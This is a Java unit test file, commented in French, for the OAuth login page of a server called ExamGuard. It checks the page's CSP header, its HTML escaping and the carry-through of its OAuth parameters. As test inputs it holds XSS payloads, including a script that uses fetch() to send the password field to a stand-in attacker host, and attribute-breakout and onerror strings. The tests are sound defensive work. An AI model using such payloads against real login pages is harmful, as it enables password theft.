package tn.supcom.examguard.iam.oauth;

import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;

import java.net.URI;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

/**
 * Le formulaire de connexion est la surface la plus sensible du serveur : c'est la que
 * le mot de passe est saisi. Un script injecte dans cette page peut le lire.
 */
class LoginPageTest {

    @Test
    void permitsTheRegisteredBrowserCallbackAndKeepsScriptAndFrameRestrictions() {
        String policy = AuthorizeResource.loginContentSecurityPolicy(
                URI.create("https://examguard.local:8443/callback?client=frontoffice"));
        assertEquals("default-src 'none'; style-src 'unsafe-inline'; form-action 'self' https://examguard.local:8443; "
                + "frame-ancestors 'none'", policy);
        assertTrue(AuthorizeResource.loginContentSecurityPolicy(null).contains("form-action 'none'"));
    }

    @Test
    @DisplayName("les cinq caracteres dangereux sont echappes")
    void escapesTheDangerousCharacters() {
        assertEquals("&amp;", LoginPage.escape("&"));
        assertEquals("&lt;", LoginPage.escape("<"));
        assertEquals("&gt;", LoginPage.escape(">"));
        assertEquals("&quot;", LoginPage.escape("\""));
        assertEquals("&#39;", LoginPage.escape("'"));
        assertEquals("", LoginPage.escape(null));
    }

    @Test
    @DisplayName("une charge XSS dans un parametre OAuth ne ressort pas executable")
    void neutralisesAnXssPayloadInAParameter() {
        // Les parametres OAuth viennent de la chaine de requete : ils sont entierement
        // sous le controle de l'appelant. Les ecrire tels quels serait un XSS reflechi
        // exactement la ou il fait le plus de degats.
        String payload = "<script>fetch('//attaquant.test?p='+document.querySelector('#p').value)</script>";
        String html = LoginPage.render(payload, "https://examguard.tr3m0x.me/callback",
                payload, "a".repeat(43), "S256", null);

        assertFalse(html.contains("<script>fetch"), "balise script reflechie");
        assertTrue(html.contains("&lt;script&gt;"), "la charge doit apparaitre echappee");
    }

    @Test
    @DisplayName("une evasion d'attribut par guillemet est neutralisee")
    void neutralisesAnAttributeBreakout() {
        // Les valeurs sont ecrites dans des attributs : sans echappement des
        // guillemets, celle-ci fermerait l'attribut et ajouterait un gestionnaire
        // d'evenement, sans jamais avoir besoin d'une balise script.
        String breakout = "x\" onfocus=\"alert(1)\" autofocus=\"";
        String html = LoginPage.render("frontoffice", "https://examguard.tr3m0x.me/callback",
                breakout, "a".repeat(43), "S256", null);

        assertFalse(html.contains("onfocus=\"alert(1)\""), "gestionnaire d'evenement injecte");
        assertTrue(html.contains("&quot;"), "les guillemets doivent etre echappes");
    }

    @Test
    @DisplayName("le message d'erreur est echappe lui aussi")
    void escapesTheErrorMessage() {
        String html = LoginPage.render("frontoffice", "https://examguard.tr3m0x.me/callback",
                "etat", "a".repeat(43), "S256", "<img src=x onerror=alert(1)>");

        assertFalse(html.contains("<img src=x"));
        assertTrue(html.contains("&lt;img"));
    }

    @Test
    @DisplayName("les parametres OAuth sont reportes pour etre renvoyes au POST")
    void carriesTheOAuthParametersThrough() {
        String challenge = "E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM";
        String html = LoginPage.render("frontoffice", "https://examguard.tr3m0x.me/callback",
                "etat-opaque", challenge, "S256", null);

        // Sans ce report, le POST perdrait le defi PKCE et l'echange serait impossible.
        assertTrue(html.contains("name=\"client_id\" value=\"frontoffice\""));
        assertTrue(html.contains("value=\"https://examguard.tr3m0x.me/callback\""));
        assertTrue(html.contains("name=\"state\" value=\"etat-opaque\""));
        assertTrue(html.contains("name=\"code_challenge\" value=\"" + challenge + "\""));
        assertTrue(html.contains("name=\"code_challenge_method\" value=\"S256\""));
        assertTrue(html.contains("name=\"username\""));
        assertTrue(html.contains("type=\"password\""));
    }

    @Test
    @DisplayName("la page ne contient aucun script et aucune ressource exterieure")
    void containsNoScriptAndNoExternalResource() {
        String html = LoginPage.render("frontoffice", "https://examguard.tr3m0x.me/callback",
                "etat", "a".repeat(43), "S256", null);

        // Ce que la CSP default-src 'none' impose de toute facon, verifie a la source :
        // chaque element ajoute a une page de connexion est une chose de plus a auditer.
        assertFalse(html.contains("<script"), "aucun script");
        assertFalse(html.contains("src=\"http"), "aucune ressource distante");
        assertFalse(html.contains("@import"), "aucune feuille de style importee");
        assertFalse(html.contains("<iframe"), "aucun cadre");
    }

    @Test
    @DisplayName("un parametre absent ne produit pas de champ cache vide")
    void omitsMissingParameters() {
        String html = LoginPage.render("frontoffice", "https://examguard.tr3m0x.me/callback",
                null, "a".repeat(43), "S256", null);

        assertFalse(html.contains("name=\"state\""),
                "un state absent ne doit pas devenir un champ vide renvoye au POST");
    }
}
